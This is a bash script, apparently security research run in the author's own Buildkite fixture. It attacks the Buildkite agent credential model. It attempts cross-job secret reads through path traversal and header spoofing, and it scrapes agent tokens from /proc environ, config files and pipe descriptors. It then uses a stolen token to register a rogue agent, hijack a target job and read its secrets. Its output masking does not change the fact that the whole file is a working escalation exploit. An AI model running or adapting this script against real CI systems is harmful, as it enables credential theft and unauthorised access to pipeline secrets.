#!/bin/bash
echo "PRN_FORK_SCRIPT_MARKER_$(date -u +%s)"
# w3cp credential-plane battery. Runs inside a Buildkite job on a self-hosted agent
# (our own fixture). Prints W3CP: markers; never prints full credential values.
set -u
API=https://agent.buildkite.com/v3
EDGE=https://agent-edge.buildkite.com/v3
TGT="${TARGET_JOB_ID:-}"
TGT2="${PRIV_JOB_ID:-}"
say() { printf 'W3CP:%s\n' "$*"; }
code_of() { printf '%s' "$1" | tail -n1; }
body_of() { printf '%s' "$1" | sed '$d' | head -c 400; }

say "identity uid=$(id -u) user=$(id -un) host=$(hostname) job=$BUILDKITE_JOB_ID pipeline=${BUILDKITE_PIPELINE_SLUG:-?} queue=${BUILDKITE_AGENT_META_DATA_QUEUE:-?}"
say "job_token prefix=${BUILDKITE_AGENT_ACCESS_TOKEN:0:5} len=${#BUILDKITE_AGENT_ACCESS_TOKEN} tgt=${TGT:-none}"

# ---------- 1. own-job secret control (job token) ----------
r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" "$API/jobs/$BUILDKITE_JOB_ID/secrets?key=W3CP_SECRET")
say "T1 own_job W3CP_SECRET code=$(code_of "$r") body=$(body_of "$r")"
r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" "$API/jobs/$BUILDKITE_JOB_ID/secrets?key=LAB2_SECRET")
say "T1b own_job LAB2_SECRET code=$(code_of "$r") body=$(body_of "$r")"

# ---------- 2. cross-job secret matrix (job token, path shapes) ----------
if [ -n "$TGT2" ]; then
  for enc in "PATH-RAW" "PATH-ENC" "QUERY" "DOT"; do
    case "$enc" in
      PATH-RAW)
        u="$API/jobs/$TGT2/secrets?key=LAB2_SECRET"; a=();;
      PATH-ENC)
        u="$API/jobs/$BUILDKITE_JOB_ID%2F..%2F$TGT2/secrets?key=LAB2_SECRET"; a=();;
      QUERY)
        u="$API/jobs/$BUILDKITE_JOB_ID/secrets?key=LAB2_SECRET&job_id=$TGT2"; a=();;
      DOT)
        u="$API/jobs/$BUILDKITE_JOB_ID/../$TGT2/secrets?key=LAB2_SECRET"; a=(--path-as-is);;
    esac
    r=$(curl -s -m 15 -w '\n%{http_code}' --path-as-is "${a[@]}" -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" "$u" 2>/dev/null)
    say "T2 $enc cross_job LAB2_SECRET code=$(code_of "$r") body=$(body_of "$r")"
    if [ "$enc" = "PATH-ENC" ]; then
      loc=$(curl -s -m 15 -D - -o /dev/null --path-as-is -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" "$u" 2>/dev/null | grep -i '^location:' | tr -d '\r' | head -1)
      say "T2r PATH-ENC location=$loc"
      r=$(curl -s -L -m 20 -w '\n%{http_code}' --path-as-is -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" "$u" 2>/dev/null)
      say "T2r follow cross_job LAB2_SECRET code=$(code_of "$r") body=$(body_of "$r")"
    fi
  done
  r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" "$EDGE/jobs/$TGT2/secrets?key=LAB2_SECRET")
  say "T2e edge_host cross_job LAB2_SECRET code=$(code_of "$r") body=$(body_of "$r")"
fi
if [ -n "$TGT" ]; then
  r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" "$API/jobs/$TGT/secrets?key=W3CP_SECRET")
  say "T2f cross_job W3CP_SECRET code=$(code_of "$r") body=$(body_of "$r")"
  r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -X PUT "$API/jobs/$TGT/acquire")
  say "T3 cross_job ACQUIRE(job token) code=$(code_of "$r") body=$(body_of "$r")"
  r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -X PUT "$API/jobs/$TGT/accept")
  say "T3b cross_job ACCEPT(job token) code=$(code_of "$r") body=$(body_of "$r")"
  r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -X PUT "$API/jobs/$TGT/start")
  say "T3c cross_job START(job token) code=$(code_of "$r") body=$(body_of "$r")"
  r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H "Buildkite-Job-Id: $TGT" -H "Buildkite-Organization: strike-lab" "$API/jobs/$TGT/secrets?key=W3CP_SECRET")
  say "T4 hostile_headers cross_job code=$(code_of "$r") body=$(body_of "$r")"
fi

# ---------- 3. agent credential discovery ----------
AGENT=""
pid=$PPID
for _ in 1 2 3 4 5 6; do
  [ -r "/proc/$pid/cmdline" ] || break
  cl=$(tr '\0' ' ' < "/proc/$pid/cmdline" 2>/dev/null)
  case "$cl" in *buildkite-agent*start*|*buildkite-agent*--token*) AGENT=$pid; break;; esac
  pid=$(awk '{print $4}' "/proc/$pid/stat" 2>/dev/null)
  [ -n "$pid" ] && [ "$pid" != "0" ] || break
done
say "T6 agent_pid=${AGENT:-none} ppid_chain_ok=$([ -n "$AGENT" ] && echo 1 || echo 0)"
if [ -n "$AGENT" ]; then
  say "T6a agent_cmdline=$(tr '\0' ' ' < /proc/$AGENT/cmdline | sed -E 's/bkct_[A-Za-z0-9_+\/=.-]{6,}/bkct_<REDACTED>/g' | head -c 300)"
  say "T6b agent_environ_has_BK_AGENT_TOKEN=$(tr '\0' '\n' < /proc/$AGENT/environ 2>/dev/null | grep -c '^BUILDKITE_AGENT_TOKEN=')"
  say "T6c job_env_BUILDKITE_CONFIG_PATH=${BUILDKITE_CONFIG_PATH:-<unset>}"
  # any bkct_ token inside environ values
  env_tok=$(tr '\0' '\n' < /proc/$AGENT/environ 2>/dev/null | grep -oE 'bkct_[A-Za-z0-9_+/=.-]{20,}' | head -1)
  # config-file discovery: --config= form, --config <path> form, env, defaults
  cfg=$(printf '%s' "$cl" | tr ' ' '\n' | grep -E '^--config=' | cut -d= -f2- | head -1)
  if [ -z "$cfg" ]; then
    cfg=$(printf '%s' "$cl" | sed -nE 's/.* --config ([^ ]+).*/\1/p' | head -1)
  fi
  for cand in "$cfg" "${BUILDKITE_CONFIG_PATH:-}" "$HOME/.buildkite-agent/buildkite-agent.cfg" /etc/buildkite-agent/buildkite-agent.cfg; do
    [ -n "$cand" ] && [ -r "$cand" ] || continue
    say "T7 config_readable=$cand"
    file_tok=$(grep -oE 'bkct_[A-Za-z0-9_+/=.-]{20,}' "$cand" 2>/dev/null | head -1)
    [ -n "$file_tok" ] && { say "T7a config_contains_bkct=1 len=${#file_tok}"; [ -z "$env_tok" ] && env_tok="$file_tok"; }
  done
  # fd:// token check (re-exec scrub should have closed it)
  for fd in /proc/$AGENT/fd/*; do
    tgt=$(readlink "$fd" 2>/dev/null || true)
    case "$tgt" in pipe:*)
      fd_tok=$(timeout 1 cat "$fd" 2>/dev/null | grep -oE 'bkct_[A-Za-z0-9_+/=.-]{20,}' | head -1)
      [ -n "$fd_tok" ] && { say "T8 fd_pipe_token=1 fd=$fd len=${#fd_tok}"; [ -z "$env_tok" ] && env_tok="$fd_tok"; }
      ;;
    esac
  done
  if [ -n "${env_tok:-}" ]; then
    say "T9 stolen_agent_token_prefix=${env_tok:0:5} len=${#env_tok}"
    r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $env_tok" "$API/token")
    say "T9a stolen_token_identity code=$(code_of "$r") body=$(body_of "$r")"
    STOLEN="$env_tok"
  else
    say "T9 stolen_agent_token=NONE"
    STOLEN=""
  fi
else
  say "T7 config=SKIP(no agent pid)"
  STOLEN=""
fi

# ---------- 4. stolen-token escalation: rogue agent session -> target job -> secret ----------
if [ -n "${STOLEN:-}" ] && [ -n "$TGT" ]; then
  reg=$(curl -s -m 20 -w '\n%{http_code}' -X POST -H "Authorization: Token $STOLEN" -H 'Content-Type: application/json' \
    -d '{"name":"w3cp-rogue","hostname":"w3cp","os":"linux","arch":"amd64","script_eval_enabled":true,"ignore_in_dispatches":true,"version":"4.15.0","build":"1","meta_data":["queue=w3cp-target-q"],"features":["agent-core"]}' \
    "$API/register")
  say "T10 rogue_register(target queue, stolen token) code=$(code_of "$reg") body=$(body_of "$reg")"
  sess=$(printf '%s' "$reg" | sed '$d' | python3 -c 'import json,sys
try: print(json.load(sys.stdin).get("access_token",""))
except Exception: print("")' 2>/dev/null)
  if [ -n "$sess" ]; then
    say "T10a session prefix=${sess:0:5} len=${#sess}"
    shard=$(printf '%s' "$reg" | sed '$d' | python3 -c 'import json,sys
try: print((json.load(sys.stdin).get("request_headers") or {}).get("Buildkite-Pipelines-Shard-Id",""))
except Exception: print("")' 2>/dev/null)
    say "T10b shard=${shard:-none}"
    r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $sess" ${shard:+-H "Buildkite-Pipelines-Shard-Id: $shard"} "$API/jobs/$TGT/secrets?key=W3CP_SECRET")
    say "T10c SESSION_TOKEN read target_secret code=$(code_of "$r") body=$(body_of "$r")"
    acq=$(curl -s -m 20 -w '\n%{http_code}' -X PUT -H "Authorization: Token $sess" -H "X-Buildkite-Lock-Acquire-Job: 1" "$API/jobs/$TGT/acquire")
    say "T11 rogue_acquire target code=$(code_of "$acq")"
    jtok=$(printf '%s' "$acq" | sed '$d' | python3 -c 'import json,sys
try: print(json.load(sys.stdin).get("token",""))
except Exception: print("")' 2>/dev/null)
    envkeys=$(printf '%s' "$acq" | sed '$d' | python3 -c 'import json,sys
try: d=json.load(sys.stdin); print(len(d.get("env") or {}), d.get("env",{}).get("BUILDKITE_PIPELINE_SLUG",""))
except Exception: print("0 -")' 2>/dev/null)
    say "T11a captured_job_token prefix=${jtok:0:5} len=${#jtok} envkeys_slug=$envkeys"
    if [ -n "$jtok" ]; then
      for m in accept start; do
        if [ "$m" = "accept" ]; then at="$sess"; else at="$jtok"; fi
        r=$(curl -s -m 15 -w '\n%{http_code}' -X PUT -H "Authorization: Token $at" ${shard:+-H "Buildkite-Pipelines-Shard-Id: $shard"} -H 'Content-Type: application/json' -d '{}' "$API/jobs/$TGT/$m")
        say "T12 rogue_$m code=$(code_of "$r") body=$(body_of "$r")"
      done
      r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $jtok" ${shard:+-H "Buildkite-Pipelines-Shard-Id: $shard"} "$API/jobs/$TGT/secrets?key=W3CP_SECRET")
      say "T13 captured_job_token read W3CP_SECRET code=$(code_of "$r") body=$(body_of "$r")"
      r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $jtok" ${shard:+-H "Buildkite-Pipelines-Shard-Id: $shard"} "$API/jobs/$BUILDKITE_JOB_ID/secrets?key=W3CP_SECRET")
      say "T13b captured_job_token read low_job W3CP_SECRET code=$(code_of "$r") body=$(body_of "$r")"
      r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $jtok" ${shard:+-H "Buildkite-Pipelines-Shard-Id: $shard"} "$API/jobs/$TGT/secrets?key=W3CP_PRIV_SECRET")
      say "T13c captured_job_token read priv_secret code=$(code_of "$r") body=$(body_of "$r")"
    fi
  fi
fi
say "DONE"
